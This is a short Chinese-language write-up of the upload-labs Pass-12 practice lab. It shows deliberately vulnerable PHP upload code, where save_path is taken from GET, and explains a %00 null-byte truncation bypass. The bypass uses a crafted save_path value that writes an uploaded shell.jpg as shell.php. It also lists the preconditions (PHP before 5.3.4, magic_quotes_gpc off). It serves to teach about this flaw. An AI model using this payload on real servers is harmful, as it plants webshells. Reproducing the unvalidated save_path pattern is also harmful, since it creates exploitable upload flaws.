# upload-labs Pass-12 %00 截断（GET）

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-12 |
| 校验 | 后缀白名单 + `save_path` 可控 |
| 绕过 | `%00` 截断 |
| 前提 | **PHP < 5.3.4** |

## 一、源码

```php
$ext_arr = array('jpg','png','gif');
$file_ext = substr($_FILES['upload_file']['name'], strrpos(...,".")+1);

if(in_array($file_ext, $ext_arr)){
    $img_path = $_GET['save_path']."/".rand(10,99).date("YmdHis").".".$file_ext;
    move_uploaded_file($temp_file, $img_path);
}
```

**`save_path` 来自 GET，完全可控。**

## 二、绕过

**上传一个 `shell.jpg`（后缀合法），同时请求里带：**

```
?save_path=../upload/shell.php%00
```

**`$img_path` 变成：**

```
../upload/shell.php%00/123456789.jpg
```

**PHP 5.3.4 以前，`%00` 之后的字符串会被截断 → 实际写入：**

```
../upload/shell.php
```

## 三、前提

| 条件 | 说明 |
| --- | --- |
| PHP < 5.3.4 | `%00` 才会截断 |
| `magic_quotes_gpc = Off` | 否则 `%00` 会被转义 |

**PHP 5.3.4+ 已修复，你这台 PHP 7.3 打不通。**

## 四、一句话

> **`%00` 是 C 字符串的结束符——PHP 早期沿用了这个行为。**
